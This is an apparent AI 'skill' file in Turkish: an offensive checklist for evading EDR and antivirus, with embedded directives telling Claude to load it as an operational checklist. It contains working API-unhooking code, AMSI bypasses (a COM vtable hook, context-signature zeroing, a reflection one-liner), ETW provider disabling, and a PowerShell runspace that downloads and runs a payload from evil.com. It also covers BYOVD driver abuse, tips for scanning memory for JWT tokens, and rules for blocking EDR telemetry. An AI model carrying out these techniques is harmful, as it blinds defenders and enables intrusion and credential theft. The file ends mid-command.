---
name: offensive-edr-evasion
description: "EDR atlatma ofansif kontrol listesi: kullanıcı/çekirdek kancalarını kaldırma (unhooking), doğrudan sistem çağrıları (direct syscalls), PPID sahteciliği, işlem enjeksiyonu varyantları, AMSI atlatma, ETW yamalama, bellek şifreleme ve davranış tabanlı atlatma. Kırmızı takım operasyonlarında EDR atlatma planlarken veya AV/EDR atlatma tekniklerini araştırırken kullanılır."
---

# Uç Nokta Algılama ve Yanıt (Endpoint Detection and Response - EDR)

## Tetikleyici İfadeler
Bu beceriyi konuşma şunlardan herhangi birini içerdiğinde kullanın:
`EDR evasion, EDR bypass, hook unhooking, direct syscalls, PPID spoofing, process injection, AMSI bypass, ETW patch, memory encryption, AV evasion, behavioral evasion, red team evasion, EDR atlatma, kanca kaldırma, doğrudan sistem çağrıları, bellek şifreleme, davranış tabanlı atlatma`

## Claude İçin Yönergeler

Bu beceri etkinleştirildiğinde:
1. Aşağıdaki tam metodolojiyi operasyonel kontrol listeniz olarak yükleyin ve uygulayın
2. Kullanıcı aksini belirtmedikçe adımları sırasıyla takip edin
3. Her teknik için geçerli hedef ve bağlama uygulanabilirliğini değerlendirin
4. Hangi kontrol listesi maddelerinin tamamlandığını takip edin
5. Bulgulara dayanarak sonraki adımları önerin

---

## Tam Metodoloji

# Uç Nokta Algılama ve Yanıt (Endpoint Detection and Response - EDR)

## Temel Bilgiler (Fundamentals)

### Antivirüs (AV) ve EDR Karşılaştırması

**Antivirüs (Önleyici Yaklaşım):**
- Statik Analiz: Dosyalardaki bilinen imzaları eşleştirme
- Dinamik Analiz: Sınırlı davranışsal izleme ve korumalı alan (sandbox) testleri
- Bilinen tehditlere karşı etkilidir; gelişmiş ve hedefli saldırılara karşı zayıftır

**EDR (Proaktif ve Araştırmacı Yaklaşım):**
- Sürekli uç nokta izleme
- Çekirdek (kernel) düzeyinde davranışsal analiz
- Anormallik tespiti ve güvenlik ihlali sonrası (post-compromise) tam görünürlük
- Olay müdahalesi ve adli araştırmayı önceliklendirir

### Windows Yürütme Akışı (Windows Execution Flow)

Windows programlarının yürütülmesi hiyerarşik bir akışı takip eder:

1. **Uygulamalar (Applications):** `firefox.exe` gibi kullanıcı programları
2. **DLL'ler:** Doğrudan düşük seviyeli erişim olmadan Windows işlevselliği sağlayan kütüphaneler
3. **Kernel32.dll:** Bellek yönetimi, süreç ve iş parçacığı oluşturma için çekirdek DLL
4. **Ntdll.dll:** NT API arabirimini çekirdeğe açan en alt seviyedeki kullanıcı kipi DLL'i
5. **Çekirdek (Kernel):** Kısıtlamasız donanım erişimine sahip merkezi işletim sistemi bileşeni

Örnek işlem akışı (bir dosya oluşturulurken):
1. Uygulama `CreateFile` fonksiyonunu çağırır
2. `CreateFile` isteği `NtCreateFile` fonksiyonuna yönlendirir
3. `Ntdll.dll` `NtCreateFile` sistem çağrısını (syscall) tetikler
4. Çekirdek dosyayı oluşturur ve tanıtıcıyı (handle) döndürür

---

## EDR Görünürlüğü (EDR Visibility)

### EDR Mimarisi ve Bileşenleri

EDR çözümleri karmaşık bir saldırı yüzeyi oluşturan birden fazla bileşenden oluşur:

**İstemci Tarafı Bileşenleri:**
- **Kullanıcı Alanı Uygulamaları:** Ana ajan süreçleri ve kullanıcı arayüzü bileşenleri
- **Çekirdek Alanı Sürücüleri:** Filtre sürücüleri (minifilters), ağ sürücüleri, yazılım sürücüleri
- **İletişim Arabirimleri:** IOCTL'ler, FilterConnectionPorts, ALPC, Adlandırılmış Boru Hatları (Named Pipes)

**Bileşen İletişim Yöntemleri:**
- **Çekirdekten Çekirdeğe:** Dışa aktarılan fonksiyonlar, IOCTL'ler
- **Kullanıcıdan Çekirdeğe:** IOCTL'ler, FilterConnectionPorts (minifiltreye özgü), ALPC
- **Kullanıcıdan Kullanıcıya:** ALPC, Adlandırılmış Borular, Dosyalar, Kayıt Defteri

**Sunucu Tarafı Bileşenleri:**
- Bulut hizmetleri ve yönetim konsolları
- Şirket içi sunucular (bazı üreticilerde)
- Ajan-bulut iletişimi için özel protokoller

### EDR Görünürlük Yöntemleri

EDR çözümleri sistem etkinliklerinde geniş görünürlük gerektirir:
- Mini-filtre sürücüleri aracılığıyla dosya sistemi izleme
- Görüntü yükleme çekirdek geri çağırmaları (image load kernel callbacks) ile süreç ve modül yükleme takibi
- ETW Ti (Threat Intelligence) aracılığıyla süreç, .NET modülü, kayıt defteri ve çekirdek nesne olayları
- NDIS ve ağ filtreleme sürücüleri aracılığıyla ağ trafiği izleme

### Statik Analiz
- İkili dosyadan bilgi çıkarma:
  - Bilinen zararlı dizgiler
  - Tehdit aktörü IP veya alan adları
  - Zararlı yazılım ikili dosya karmaları

### Dinamik Analiz
- İkili dosyayı korumalı alanda (sandbox) çalıştırıp gözlemleme:
  - Ağ bağlantıları
  - Kayıt defteri değişiklikleri
  - Bellek erişimleri
  - Dosya oluşturma ve silme işlemleri
  - Antimalware Scan Interface (AMSI)

### Davranışsal Analiz
- Yürütülürken ikili dosyayı gözlemleme, fonksiyonlara ve sistem çağrılarına kanca takma:
  - Kullanıcı eylemleri
  - Sistem çağrıları
  - Çekirdek geri çağırmaları
  - Komut satırında yürütülen komutlar
  - Kodu hangi sürecin yürüttüğü
  - Windows Olay İzleme (ETW)

---

## Tespit Yöntemleri (Detection Methods)

### AV İmza Taraması
- Bilinen imzaları (YARA kuralları) kullanarak dosyaları tarar
- Tipik olarak yükleyicileri ve bırakıcıları hedefler
- Öncelikle diskteki dosyaların statik analizidir

### AV Öykünmesi (Emulation)
- Şüpheli programları simüle edilmiş bir ortamda çalıştırır
- Gerçek kodu yürütmeden davranışsal tetikleyicileri yakalar
- Karartılmış zararlı yazılımları tespit etmek için kullanılır

### Kullanıcı Kipi Kancaları (Usermode Hooks)
- EDR, kullanıcı alanındaki kritik API çağrılarını (`ntdll.dll`) kancalar
- Süreç oluşturma, bellek ayırma ve ağ işlemlerini izler
- Yürütme devam etmeden önce denetim yapılmasına olanak tanır

### Çekirdek Telemetrisi
- Olayları doğrudan çekirdekten izler
- Dosya, kayıt defteri, süreç ve ağ işlemlerini yakalar
- Daha alt seviyede çalıştığı için atlatılması daha zordur

### Bellek Taraması
- Bilinen imzalar için süreç belleğini tarar
- Şüpheli davranışlara göre tetiklenir
- Kabuk kodu, şifreleme ve zararlı dizgileri arar
- **Modern Bağlam:**
  - Saldırganlar süreç belleğini kimlik doğrulama belirteçleri gibi hassas yapılar için de tarar. Copilot/IDE entegrasyonları, sohbet asistanları ve tarayıcı uzantıları Bearer/JWT belirteçlerini bellekte önbelleğe alır.
  - Pratik önceliklendirme: `"Authorization: Bearer"`, `"eyJ"` (base64 JWT öneki) veya sağlayıcıya özgü başlıkları arayın; veri sızdırma kurallarını tetiklememek için asgari sayfaları dökümleyin.

---

## Laboratuvar Operasyonel Güvenlik Hızlı Başlangıç (OpSec Quickstart)

- **Çalıştırma Öncesi:**
  - Ağ: Üretici EDR/XDR uç noktalarını engelleyin veya havuzlayın (sinkhole); buluta örnek göndermeyi kapatın; laboratuvar ana makinelerini etiketleyin.
  - Koruma anlık görüntüsü: `Get-ProcessMitigation -System`; `Get-CimInstance Win32_DeviceGuard` (VBS/HVCI/KDP); `Get-MpPreference` (ASR/Cloud).
  - Olay taban çizgisi: `Microsoft-Windows-CodeIntegrity/Operational`, `Security (4688/4689)`, `Microsoft-Windows-Sense/Operational`, Sysmon (varsa) günlüklerini izleyin.
- **Enjeksiyon Hijyeni:**
  - 24H2 hotpatch yükleyici denetimlerini atlatmak için `MEM_PRIVATE` RWX yerine `MEM_IMAGE` eşlemelerini (ghosting/herpaderping/overwriting) tercih edin.
  - XFG/CET gereksinimlerini karşılayın: İçe aktarma thunk'ları üzerinden atlayın; dolaylı hedeflerde IBT `ENDBR64` bulundurun; sistem çağrılarında inandırıcı `ntdll` yığın çerçeveleri oluşturun.
  - Gürültülü API'lerden kaçının: `alloc/write/exec` adımlarını zamana yayın; APC + `NtContinue` pivotlarını tercih edin; iş parçacığı bağlamlarını tutarlı tutun.
- **Telemetriyi Asgariye İndirme:**
  - Uzun ömürlü kanallarda gecikme sapması (jitter) kullanın; gürültülü HTTP/1 yerine adlandırılmış boru hattı veya HTTP/3 tercih edin; yükleme aralıklarını sınırlandırın.
  - Betik bloğu günlüklerini azaltmak için PowerShell konsolu yerine COM/runspace kullanın; AMSI tarafından bayraklanan başlangıçlardan kaçının.
- **Temizleme (Cleanup):**
  - Hizmetleri, görevleri ve sürücüleri kaldırın; SDDL izinlerini geri yükleyin; kayıt defteri ilkelerini eski haline getirin ve korumaları yeniden açın.
  - Kullanıcı önbelleklerini (Son Dosyalar, Hızlı Erişim Listeleri) ve test sırasında etkinleştirilen ETW sağlayıcılarını temizleyin.

### Bellek Bölgeleri
- Şüpheli bellek ayırma desenlerini izler
- RWX (okuma-yazma-yürütme) bölgelerini bayraklar
- RW'den RX'e dönüşen bölgeleri takip eder

### Çağrı Yığını Analizi (Callstack Analysis)
- Şüpheli fonksiyonların çağrı yığınını inceler
- Kritik işlemlerin meşru kökenini doğrular
- Olağan dışı fonksiyon çağrı zincirlerini tespit eder

### Kanca Uygulama Mekanizması
EDR'lar PatchGuard nedeniyle çekirdek belleğini doğrudan kancalayamaz; bu nedenle:
1. Kendi DLL'lerini yeni başlatılan süreçlere enjekte ederler
2. Zararlı yazılım engellemeden veya eşlemeyi kaldırmadan önce konumlanırlar
3. `_PEB` yapısını ayarlar, sürecin IAT/EAT tablolarını ve fonksiyon başlangıçlarını kancalarlar
4. Trampolinler, kancalar ve yönlendirmeler uygularlar

### ETW İzleme ve Olay Korelasyonu
- EDR, ETW Ti tarafından üretilen süreç bazlı etkinliklerle halka arabelleği tutar:
  - Süreçler, komut satırları, üst-alt ilişkileri
  - Dosya, kayıt defteri, süreç açma/yazma işlemleri
  - Oluşturulan iş parçacıkları, çağrı yığınları, başlangıç adresleri
  - Çağrılan yerel sistem fonksiyonları
  - Oluşturulan .NET AppDomain'leri, yüklenen .NET derlemeleri, statik sınıf adları ve metotlar
- Yüksek doğruluklu bir uyarı (örneğin LSASS açılması), toplanan etkinliklerin zamansal korelasyonunu tetikler.

#### Kabuk Kodu Yükleyici Kalıbı

Geleneksel yükleyiciler tipik olarak şu kalıbı izler:

```c
char *shellcode = "\xAA\xBB...";
char *dest = VirtualAlloc(NULL, 0x1234, 0x3000, PAGE_READWRITE);
memcpy(dest, shellcode, 0x1234);
VirtualProtect(dest, 0x1234, PAGE_EXECUTE_READ, &result);
(*(void(*)())(dest))();  // dest adresine atla: kabuk kodunu çalıştır
```

---

## Doğrudan EDR Altyapısına Saldırı (Attacking EDR Infrastructure Directly)

### Sürücü Saldırı Yüzeyi Analizi

Düşük ayrıcalıklı bir kullanıcı perspektifinden EDR sürücülerinin analizi:

#### 1. Sürücü Keşfi

**Statik Analiz:**
```powershell
# Yüklü sürücüleri listeleme
driverquery /v
Get-WindowsDriver -Online -All

# WMI kullanarak EDR sürücülerini sorgulama
Get-WmiObject Win32_PnPSignedDriver | Select-String "EDR_Vendor"
```

**Dinamik Analiz:**
```powershell
# Servis sorgulama
sc query type= driver state= all

# Process Monitor filtresi: Process and Thread Activity -> Show Image/DLL
```

#### 2. Arabirim Numaralandırma
- **Aygıt Sürücüsü Arabirimleri:** WinObj içinde `GLOBAL??` altında Sembolik Bağlantılar olarak listelenir; `\\.\DEVICE_NAME` biçiminde erişilir. Araçlar: WinObj (Sysinternals), DeviceTree.
- **Mini-Filtre Arabirimleri:** WinObj'de "FilterConnectionPort" nesneleri olarak listelenir; `FltCreateCommunicationPort` API'si ile iletişim kurulur (örneğin `\CyvrFsfd`, `\SophosPortName`).

#### 3. Erişim İzinleri (ACL) Analizi

**Aygıt Sürücüsü ACL Denetimi:**
```cpp
// WinDbg örneği:
!object \Device\DeviceName
!sd <SecurityDescriptor_Address> 1
```

**FilterConnectionPort ACL Denetimi:**
```powershell
# James Forshaw'ın NtObjectManager aracını kullanarak
Get-FilterConnectionPort -Path "\FilterPortName"

# WinDbg içinde:
!object \FilterPortName
dx (((nt!_OBJECT_HEADER*)0xAddress)->SecurityDescriptor & ~0xa)
!sd <SecurityDescriptor_Address> 1
```

#### 4. Arabirim İşlevsellik Analizi
- Aygıt sürücüsü iletişimi: `DeviceIoControl()` → `IRP_MJ_DEVICE_CONTROL`. IOCTL kodları fonksiyonları ayırır.
- FilterConnectionPort iletişimi: `ConnectNotifyCallback`, `DisconnectNotifyCallback`, `MessageNotifyCallback` fonksiyonları kullanılır.

#### 5. Yaygın EDR Sürücü Arabirimleri
- **Palo Alto Cortex XDR:**
  - `\\.\PaloEdrControlDevice` (`tedrdrv.sys`): ~20 IOCTL işleyicisi
  - `\\.\CyvrMit` (`cyvrmtgn.sys`): Eski Cyvera arabirimi
  - `\\.\PANWEdrPersistentDevice11343` (`tedrpers-<version>.sys`): Kalıcı aygıt arabirimi
  - Araştırma bulguları: IOCTL `0x2260D8`, düşük yetkili kullanıcılara 3088 baytlık istatistik verisi döndürür.
- **Sophos Intercept X:**
  - FilterConnectionPort: `\SophosPortName`

#### 6. Neden EDR'lar Açık ACL'lere Sahiptir?
- Ajan, düşük ayrıcalıklı süreçlere (`word.exe` gibi) DLL enjekte eder.
- Enjekte edilen DLL'ler doğrudan IOCTL'ler aracılığıyla sürücülerle iletişim kurar.
- Sürücüler yalnızca süreç ayrıcalık düzeyine göre kısıtlama yapamadığından, meşru injected süreçleri barındırmak için daha geniş/izin verici ACL'ler tanımlanır.

---

## Atlatma Teknikleri (Evasion Techniques)

### Bellek Tabanlı Atlatma (Memory-Based Evasion)

#### EDR-Freeze
Windows Hata Raporlama (WER) altyapısını kullanarak EDR/AV süreçlerini geçici olarak devre dışı bırakma tekniğidir:

##### Mekanizma
- `WerFault.exe` ve Windows Hata Raporlama altyapısını suistimal eder.
- Hedef EDR/AV sürecinin tüm iş parçacıklarını süresiz olarak askıya alır (suspend).
- Çekirdek kipi erişimi veya sürücü istismarı gerektirmez; tamamen kullanıcı kipinde çalışır.

##### Teknik Uygulama
- Hedef güvenlik sürecine WER arıza enjeksiyonu tetiklenir.
- WER, çökme dökümü oluşturmak için tüm iş parçacıklarını askıya alır.
- Saldırgan, çökme işlemini tamamlamadan askıya alınmış durumu korur.
- Hedef süreç canlı kalır ancak işlevsiz hale gelir.

##### Avantajlar ve Sınırlar
- Varsayılan WER yapılandırmalarında yetki yükseltme gerektirmez.
- Süreç sonlandırma tespit sezgisellerinden kaçınır.
- Çekirdek sürücülerini kaldırmadan geçici devre dışı bırakma sağlar.
- Mavi takım tespiti: EDR süreç kimliklerini hedefleyen `OpenProcess` ile birlikte `PssSuspendProcess` / `PssSuspendThread` API çağrılarını veya olağan dışı kaynak süreçlerle Olay Kimliği 1001'i (Windows Error Reporting) izleyin.

#### Bellek Şifreleme ve Uyku Gizleme (Sleep Obfuscation)
- Kullanılmadığında bellekteki kabuk kodunu şifreleme teknikleri:
  - SWAPPALA / SLE(A)PING, Thread Pool / Pool Party, Gargoyle, Ekko, Cronos, Foliage.
- [Ekko](https://github.com/Cracked5pider/Ekko) ve [FOLIAGE](https://github.com/y11en/FOLIAGE): `_CONTEXT` yapısını önceden ayarlayarak `EIP/RIP` değerini yerel API'ye yönlendirir ve `NtContinue` ile APC zamanlayarak çağrıyı gerçekleştirir.

#### Güvenli Korumalı Alanlar (VBS Enclaves)
- Sanallaştırma Tabanlı Güvenlik (VBS) alanları, çekirdek kipi sensörlerinin bile normal koşullarda denetleyemediği yalıtılmış bir kullanıcı kipi TEE ortamı sunar.
- Kapsam: Windows 11 ≤ 23H2 sürümlerinde eski EKU ile imzalanmış enklavlar çalışmaya devam eder; Windows 11 24H2+ ve Windows Server 2025 yeni EKU'larla VBS enklavlarını tam destekler.
- Güvenlik düzeltmesi: CVE-2024-49076 (VBS Enclave EoP) güncellemesini doğrulayın.

#### Zararlı Yazılım Sanallaştırması (Malware Virtualization)
- Yerel makine kodu yerine bayt kodu yürütmek için özel bir sanal makine gömer.
- Talimat karartması yoluyla statik ve dinamik analizi zorlaştırır.
- Çoklu sanal makine (Multi-VM) yaklaşımı sezgisel desen tespitini bozar ve EDR korelasyonunu şaşırtmak için "ETW gürültüsü" oluşturur.

#### QEMU Tabanlı Sanallaştırma Atlatması
- Konak tabanlı EDR tespitinden kaçınmak için konuk işletim sistemi içinde kötü amaçlı kod çalıştırma.
- ~50MB'lık Tiny Core Linux konuk işletim sistemi olarak kullanılır.
- Dağıtım ve çalıştırma için VBS betikleri ve `tc.exe`:

```vbs
Set shell = CreateObject("WScript.Shell")
shell.Run "tc.exe -m 512 -hda tc.qcow2 -netdev user,id=net0 -device e1000,netdev=net0"
```

```conf
# QEMU yapılandırma dosyası (upd.conf)
-m 512
-hda tc.qcow2
-netdev user,id=net0
-device e1000,netdev=net0
```

- Konuk sanal makine içinde SSH servisi yapılandırması ve HTTPS trafiğiyle karışması için 443 bağlantı noktası üzerinden ters SSH tünelleri açma.

---

### Kanca Atlatma (Hook Evasion)

#### Kancaları Kaldırma (Unhooking)
- Zararlı yazılım, yükünü çalıştırmadan önce EDR kancalarının üzerine yazar.
- Temiz bir `ntdll.dll` kopyası diskten okunarak veya askıya alınmış bir işlemden kopyalanarak bellekteki kancalı fonksiyonların üzerine yazılabilir.
- **Modern Bağlam:** Yalnızca kullanıcı kipi kancalarını kaldırmak modern EDR'ları atlatmaya yetmeyebilir; çekirdek geri çağırmaları ve ETW telemetrisi bağımsız çalışır.

##### AV Atlatması İçin API Kancalarını Kaldırma (API Unhooking)
- Çoğu EDR/AV, Windows API'lerinin ilk baytlarını `JMP` talimatı (`0xE9` işlem kodu) ile değiştirerek kancalar.
- Kancalı API'leri tespit etme ve temizleme örneği:

```c
// Hedef API fonksiyonunun adresini bulma
HANDLE kernelbase_handle = GetModuleHandle("kernel32");
LPVOID CreateRemoteThread_address = GetProcAddress(kernelbase_handle, "CreateRemoteThread");

// Fonksiyon kancalanmış mı kontrol et (ilk bayt 0xE9 mu?)
byte first_byte = (byte)*(char*)CreateRemoteThread_address;
if (first_byte == 0xe9) {
    // Orijinal baytları geri yükle
    char original_bytes[] = "\x4C\x8B\xDC\x48\x83"; // Orijinal prolog baytları
    WriteProcessMemory(GetCurrentProcess(), CreateRemoteThread_address, original_bytes, 5, NULL);
}
```

#### Doğrudan Sistem Çağrıları (Direct System Calls)
- Sistem DLL'indeki kancayı atlayarak montaj kodu üzerinden doğrudan çekirdeğe sistem çağrısı yapma.
- Araçlar:
  - [FreshyCalls](https://github.com/crummie5/FreshyCalls): Sistem çağrısı adreslerini sıralama
  - [SysWhispers2](https://github.com/jthuraisamy/SysWhispers2): Modernleştirilmiş sistem çağrısı çözümleme
  - [SysWhispers3](https://github.com/klezVirus/SysWhispers3): x86/Wow64 desteği
  - [Runtime Function Table](https://www.mdsec.co.uk/2022/04/resolving-system-service-numbers-using-the-exception-directory/): Güvenilir SSN hesaplaması
- **Modern EDR Uyarısı:** Büyük EDR satıcıları artık `ntdll.dll` dışından kaynaklanan sistem çağrılarını tespit etmektedir; geçiş öncesinde inandırıcı bir `ntdll` çerçevesi ekleyen dönüş adresi kopyalama gadget'ları kullanılmalıdır.

#### Dolaylı Sistem Çağrıları (Indirect System Calls)
- Montaj kodunda sistem çağrısını hazırlayıp ardından `ntdll.dll` içindeki meşru bir `syscall` talimatına atlama (JMP) tekniğidir. Çağrı yığını meşru görünür.

#### Çekirdek Kipi EDR Katilleri (BYOVD - Bring Your Own Vulnerable Driver)
- Meşru olarak imzalanmış ancak zafiyetli sürücüler (`rtcore64.sys`, `iqvw64e.sys`, `terminator.sys`, `LnvMSRIO.sys` CVE-2025-8061) sisteme yüklenir.
- Çekirdek kipi bildirim geri çağırmaları (`PsSetCreateProcessNotifyRoutine`, `ObRegisterCallbacks`) yamalanarak veya kaydı silinerek EDR kör edilir.
- `DriverSiPolicy.p7b` engelleme listesi Windows 11 22H2+ üzerinde varsayılan olarak açıktır ve sürekli güncellenir; bu nedenle modern zincirler genellikle iki aşamalı sürücü gerektirir.

---

### Kullanıcı Kipi Uygulama İzin Listesi Atlatma (BYOVA)

- **Güvenlik Açığı Olan Güvenilir Uygulamaları Suistimal Etme:**
  - Güvenilen, imzalı bir Electron uygulaması (örneğin eski sürüm VSCode), V8 JavaScript motorundaki bilinen bir güvenlik açığı ile birlikte taşıyıcı olarak kullanılır.
  - Uygulamanın `main.js` dosyası yerel kabuk kodu çalıştıran bir V8 istismarı ile değiştirilir.
  - Uygulama beyaz listede olduğundan WDAC çalışmasına izin verir; kabuk kodu JIT derleyicisi nedeniyle doğal olarak RWX bellek kullanan tarayıcı benzeri bir süreç bağlamında çalışır.

---

### Süreç Manipülasyonu (Process Manipulation)

#### Early Cascade Injection
- Kernel kipinden kullanıcı kipine geçiş anında (`LdrInitializeThunk`) ve süreç oluşturma geri çağırmalarında (`g_pfnSE_DllLoaded`) hedef alır.
- EDR tespit ölçütleri ve kancaları henüz başlatılmadan önce zararlı kodu çalıştırır.

#### Erken Başlatma Atlatması (Early Startup Bypass)
- Sistem başlangıcında çekirdek sürücüsü yüklense bile kullanıcı kipi ajan kancaları henüz kurulmadan önceki zaman penceresinde yük çalıştırma (Cortex XDR üzerinde Mimikatz çalıştırma örneği).

#### Bekleyen İş Parçacığı Ele Geçirme (Waiting Thread Hijacking - WTH)
- Şüpheli `SuspendThread`/`ResumeThread` ve `SetThreadContext` API'lerinden kaçınır.
- `NtQuerySystemInformation`, `GetThreadContext`, `ReadProcessMemory`, `VirtualAllocEx`, `WriteProcessMemory`, `VirtualProtectEx` kullanarak bekleyen bir iş parçacığının akışını ele geçirir.

#### PPID Sahteciliği (PPID Spoofing)
- Süreci sahte bir üst süreç kimliği (Parent Process ID) ile başlatarak işlem ağacı analizini yanıltma.

#### İşlem Gizleme (Process Hiding via IRQL Raising)
- Geçerli CPU çekirdeğinin IRQL düzeyini yükseltip diğer çekirdeklere DPC'ler göndererek EDR izlemesini geçici olarak durdurma:

```c
irql = RaiseIRQL();
dpcPtr = AcquireLock();
do_stuff();
ReleaseLock(dpcPtr);
LowerIRQL(irql);
```

#### Intel ShaderCache Dizini Üzerinden UAC Atlatma
- `%LOCALAPPDATA%\LocalLow\Intel\ShaderCache` üzerindeki zayıf izinleri suistimal etme; dizin birleşimi (junction) ve sembolik bağ oluşturarak otomatik yükseltilen işlemlerin (örneğin `taskmgr.exe`) `System32` altına dosya (`oci.dll`) yazmasını sağlama ve ardından DLL hijacking ile yetki yükseltme.

#### PPL (Protected Process Light) Atlatma
- EDR'ın ana sürecini (`cyserver.exe`) PPL koruması olmadan başlatan alternatif bir Windows hizmeti (`sc create fake_cyserver ...`) yapılandırarak saldırı yüzeyini genişletme.

#### `NtCreateUserProcess` ile Gizli Süreç Oluşturma
- `kernel32.dll!CreateProcessW` üzerindeki kancaları atlamak için doğrudan `ntdll.dll!NtCreateUserProcess` fonksiyonunu çağırma.
- `RTL_USER_PROCESS_PARAMETERS`, `PS_CREATE_INFO` ve `PS_ATTRIBUTE_LIST` yapılarını manuel olarak hazırlar.

---

### Çağrı Yığını Manipülasyonu (Callstack Manipulation)

#### Dönüş Adresinin Üzerine Sıfır Yazma
- Şüpheli fonksiyon çağrılmadan önce dönüş adresini (`RetAddr := 0`) geçici olarak sıfırlayarak `DbgHelp!StackWalk64` yığın çözme algoritmasını sonlandırma; API döndüğünde adresi geri yükleme.

#### Çağrı Yığını Aldatmacası (Callstack Spoofing)
- Yığını meşru bir yürütme akışından gelmiş gibi gösterme:
  - ThreadStackSpoofer, CallStackSpoofer, AceLdr, CallStackMasker, Unwinder, TitanLdr.
  - [uwd](https://github.com/joaoviictorti/uwd): Rust ile yazılmış, hem sentetik (Synthetic) hem de JOP gadget tabanlı yığın uyumsuzluğu (Desync) yöntemlerini destekleyen kütüphane.

---

### Kontrol Akışı Manipülasyonu

#### Veri İşaretçileri Üzerinden Kontrol Akışı Ele Geçirme
- Yazılabilir bellek bölümlerindeki (`.data`) fonksiyon işaretçilerinin üzerine yazma (örneğin `combase.dll!__guard_check_icall_fptr`); `VirtualProtectEx` çağırma zorunluluğunu ortadan kaldırarak gürültüyü azaltır.

#### Hookchain
- SSN çözümleme, kritik fonksiyonları haritalama, IAT kancalarını önceden yerleştirme ve dolaylı sistem çağrılarını birleştirerek EDR'ı atlatma.

---

### ETW ve AMSI Atlatma

#### ETW Yamalama ve Korumasız Alternatifler
- `ntdll!EtwEventWrite` fonksiyonunu `ret` ile yamalama veya `ntdll!EtwEventUnregister` ile izlemeyi kapatma.
- Defender motoru bilinen bayt yamalarını kısa sürede yeniden kancalayabilir; bu nedenle kancasız (patchless) yöntemler tercih edilmelidir.

#### Modern ve Yamasız (Patchless) AMSI Atlatma Teknikleri

Classic `AmsiScanBuffer` yamalama artık **VirTool:Win64/HBPAmsibyp.A** imzasıyla yakalanmaktadır.

**1. COM VTable Kancalama Yöntemi:**
`AmsiScanBuffer` yerine `amsi.dll` içindeki `IAmsiStream` COM arabirimini kancalayın:

```cpp
typedef interface IAmsiStream IAmsiStream;

HRESULT HookAmsiStream() {
    HMODULE hAmsi = GetModuleHandleA("amsi.dll");
    if (!hAmsi) return E_FAIL;

    LPVOID** ppVTable = /* IAmsiStream örneğini bul */;

    DWORD oldProtect;
    VirtualProtect(ppVTable, sizeof(LPVOID) * 10, PAGE_READWRITE, &oldProtect);

    // Fonksiyon işaretçisini E_NOTIMPL döndüren stub ile değiştir
    ppVTable[0] = (LPVOID*)MyQueryInterface;

    VirtualProtect(ppVTable, sizeof(LPVOID) * 10, oldProtect, &oldProtect);
    return S_OK;
}

HRESULT STDMETHODCALLTYPE MyQueryInterface(IUnknown* This, REFIID riid, void** ppv) {
    // Taramayı atlamak için E_NOTIMPL döndür
    return E_NOTIMPL;
}
```

**2. ETW Sağlayıcı Kaydı Manipülasyonu:**
Doğrudan bayt yamalamadan ETW sağlayıcısını devre dışı bırakma:

```cpp
#include <evntrace.h>

BOOL DisableETWProvider(LPCGUID ProviderGuid) {
    EVENT_TRACE_PROPERTIES props = {0};
    props.Wnode.BufferSize = sizeof(EVENT_TRACE_PROPERTIES);
    props.Wnode.Guid = *ProviderGuid;
    props.Wnode.ClientContext = 1;
    props.Wnode.Flags = WNODE_FLAG_TRACED_GUID;
    props.LogFileMode = EVENT_TRACE_REAL_TIME_MODE;

    return ControlTraceA(0, "EventLog-Application", &props, EVENT_TRACE_CONTROL_STOP) == ERROR_SUCCESS;
}

GUID PowerShellProvider = { 0xA0C1853B, 0x5C40, 0x4B15,
    { 0x8B, 0x66, 0xD7, 0x4F, 0x9C, 0x91, 0xCC, 0x4C } };
DisableETWProvider(&PowerShellProvider);
```

**3. AMSI Bağlam Manipülasyonu:**
`AMSI_CONTEXT` yapısındaki `Signature` (`0x49534D41` - 'AMSI') alanını sıfırlayarak bağlamı geçersiz kılma:

```cpp
typedef struct _AMSI_CONTEXT {
    DWORD Signature;      // 'AMSI' (0x49534D41)
    PVOID Session;
} AMSI_CONTEXT, *PAMSI_CONTEXT;

BOOL BypassAmsiContext(PAMSI_CONTEXT pContext) {
    if (pContext->Signature != 0x49534D41) return FALSE;

    DWORD oldProtect;
    VirtualProtect(pContext, sizeof(DWORD), PAGE_READWRITE, &oldProtect);
    pContext->Signature = 0;  // Geçersiz kıl
    VirtualProtect(pContext, sizeof(DWORD), oldProtect, &oldProtect);
    return TRUE;
}
```

**4. PowerShell Runspace Alternatifi (Yamasız):**
AMSI kancalarından arındırılmış tam dilli bir PowerShell runspace oluşturma:

```csharp
using System.Management.Automation;
using System.Management.Automation.Runspaces;

var initialSessionState = InitialSessionState.CreateDefault();
initialSessionState.LanguageMode = PSLanguageMode.FullLanguage;

var runspace = RunspaceFactory.CreateRunspace(initialSessionState);
runspace.Open();

var pipeline = runspace.CreatePipeline();
pipeline.Commands.AddScript("IEX (New-Object Net.WebClient).DownloadString('http://evil.com/payload.ps1')");
pipeline.Invoke();
```

**5. Yalnızca Bellek İçi Yansıma (Reflection):**

```powershell
$a = [Ref].Assembly.GetTypes()
ForEach($b in $a) {
    if ($b.Name -like "*iUtils") {
        $c = $b.GetFields('NonPublic,Static')
        ForEach($d in $c) {
            if ($d.Name -like "*Context") {
                $d.SetValue($null, 0)
            }
        }
    }
}
```

---

### Platform Gerçekleri ve Defender Avları

#### Windows 11
- **24H2+ Güvenlik Taban Çizgisi:** Donanım Destekli Yığın Koruması (CET/Gölge Yığını) basit çağrı yığını aldatmacasını bozar; LSASS koruması (RunAsPPL) yeni kurulumlarda varsayılan olarak açıktır.
- **Üç Aylık Savunmasız Sürücü Engelleme Listesi:** `DriverSiPolicy.p7b` Windows 11 22H2+ üzerinde varsayılan olarak açıktır ve Salı Yamaları ile güncellenir.
- **Çekirdek Veri Koruması (KDP):** EDR kod sayfalarını çekirdek sürücülerine karşı bile salt okunur yapar.
- **Gizli Bilgi İşlem (Confidential Computing):** Intel TDX ve AMD SEV-SNP sanal makineleri hipervizör denetiminden korur.

#### macOS ve Linux/Kubernetes
- macOS: EndpointSecurity (ES) olayları ve birleşik günlükler (`sender=syspolicyd`); TCC.db değişiklikleri izlenir.
- Linux/Kubernetes: eBPF program/harita döngüleri (Falco, Tetragon) ve çalışma zamanı soketleri denetlenir.

---

### Ağ Tabanlı EDR Susturma

#### İkincil IP Adresleriyle Havuzlama (Sinkholing)
- EDR'ın telemetri sunucu IP adreslerini yerel ağ bağdaştırıcısına ikincil IP olarak atayarak (`New-NetIPAddress ... -PrefixLength 32` veya `netsh`) trafiğin dışarı çıkmasını engelleme.

#### IPSec Filtre Kuralları ile EDR Trafiğini Engelleme
```powershell
netsh ipsec static add policy name=BlockPolicy description="Block EDR Comms"
netsh ipsec static set policy name=BlockPolicy assign=y
